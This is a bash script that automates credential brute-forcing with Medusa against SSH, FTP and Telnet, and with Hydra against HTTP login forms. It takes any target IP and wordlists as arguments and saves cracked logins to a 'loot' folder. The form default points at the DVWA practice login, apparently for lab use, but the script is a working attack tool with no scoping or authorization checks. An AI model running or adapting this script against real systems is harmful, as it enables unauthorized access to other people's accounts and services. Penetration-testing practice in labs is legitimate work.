#!/usr/bin/env bash
set -euo pipefail

if [ "$#" -lt 2 ]; then
  cat >&2 <<EOF
usage: $0 <service> <target-ip> [users-file] [passwords-file] [form-string]
  service: ssh | ftp | telnet | http-form
  form-string: only for http-form; defaults to the DVWA login form
EOF
  exit 1
fi

service="$1"
target="$2"
users="${3:-wordlists/users.txt}"
passwords="${4:-wordlists/passwords.txt}"
out_dir="loot"
mkdir -p "$out_dir"

run_medusa() {
  local mod="$1"
  echo "[*] medusa -h $target -M $mod"
  medusa -h "$target" -U "$users" -P "$passwords" -M "$mod" -t 4 -O "$out_dir/medusa_${service}.log"
}

case "$service" in
  ssh)    run_medusa ssh ;;
  ftp)    run_medusa ftp ;;
  telnet) run_medusa telnet ;;
  http-form)
    form="${5:-/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed}"
    echo "[*] hydra http-post-form on $target ($form)"
    hydra -L "$users" -P "$passwords" "$target" \
      http-post-form "$form" -f \
      -o "$out_dir/hydra_http.log"
    ;;
  *)
    echo "unknown service: $service" >&2
    exit 1
    ;;
esac

echo "[*] Results in $out_dir/"
